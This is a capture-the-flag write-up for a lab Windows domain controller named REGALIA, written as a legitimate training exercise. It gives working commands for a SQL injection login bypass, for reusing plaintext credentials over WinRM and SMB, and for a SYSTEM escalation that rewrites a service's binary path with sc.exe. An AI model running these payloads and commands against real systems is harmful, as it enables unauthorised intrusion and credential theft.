## The box

REGALIA is a medium Windows domain controller running a PHP staff portal on IIS. The chain is a SQL injection in the login form, plaintext service passwords in the portal database, an AS-REP roastable account on the competition build, and a Windows service hijack for SYSTEM.

## The portal and the login injection

login.php builds its query by string concatenation, a comment in the source calls it the legacy SSO bridge query. A quote in the username with a comment terminator bypasses the password check entirely:

```bash
$ curl -s -X POST http://regalia.ulfr/login.php --data "username=s.hamilton'--&password=x" -i | head -1
HTTP/1.1 302 Found
```

![the staff portal login with the SQLi payload](images/regalia/login_filled.png)

The dashboard renders the staff table, and the underlying database stores staff passwords in plain text. The registry clerk account goes straight to WinRM:

```bash
$ nxc winrm 10.10.112.28 -u e.finch -p 'F1nch@Regal2024!'
WINRM 10.10.112.28 5985 DC01 [+] regalia.ulfr\e.finch:F1nch@Regal2024! (Pwn3d!)
$ nxc winrm 10.10.112.28 -u e.finch -p 'F1nch@Regal2024!' -X 'type C:\Users\e.finch\Desktop\user.txt'
nestcon{user_cb94060a7d6b74ec}
```

![the staff dashboard behind the SQLi bypass](images/regalia/dashboard_bypassed.png)

## The service account, password reuse

During the competition run svc_registrar had kerberos preauth disabled, so we roasted it and cracked the hash. On the replay build the preauth flag is gone, but the box hands you the password anyway. The portal seed file carries the comment that the password column syncs nightly from AD by the SSO bridge, so the staff table is a live password store, and svc_registrar reuses j.pope's portal password:

```bash
$ nxc smb 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24'
SMB 10.10.112.28 445 DC01 [+] regalia.ulfr\svc_registrar:P0pe!Archive24
```

## SYSTEM by hijacking RoyalSyncSvc

svc_registrar can not do much on the box either, except one thing that matters. It has change configuration rights on the RoyalSyncSvc service. That service runs as SYSTEM, and its binary path can be rewritten by a service account with those rights:

```bash
$ sc.exe qc RoyalSyncSvc
BINARY_PATH_NAME   : C:\Windows\System32\timeout.exe /t 86400 /nobreak
SERVICE_START_NAME : LocalSystem
$ sc.exe config RoyalSyncSvc binPath= "cmd.exe /c copy /Y C:\Users\Administrator\Desktop\root.txt C:\RoyalRegistry\backup\rootflag.txt"
[SC] ChangeServiceConfig SUCCESS
$ sc.exe start RoyalSyncSvc
[SC] StartService FAILED 1053:
```

The 1053 is cosmetic: cmd exits without a service dispatcher, the copy already ran as SYSTEM. The RegistryBackup$ share carries the loot out, and the direct read stays blocked by an explicit deny ACE for e.finch on root.txt:

```bash
$ smbclient //10.10.112.28/RegistryBackup$ -U 'REGALIA\e.finch%F1nch@Regal2024!' -c 'get rootflag.txt'
nestcon{root_a3aadabdbeb29d1f}
```

![the service hijack and the SYSTEM copy of the root flag](images/regalia/t3_root.png)

Two traps on this box are worth writing down. The nightly crown archive sync story hands you svc_crown credentials that do authenticate against the domain, but the sync job itself never runs, so waiting for it is wasted time. And the flag injection script in C:\Ulfr resets e.finch's password and restores the service binary path after a hijack, so clean up after yourself if you want the box to behave on the next run.
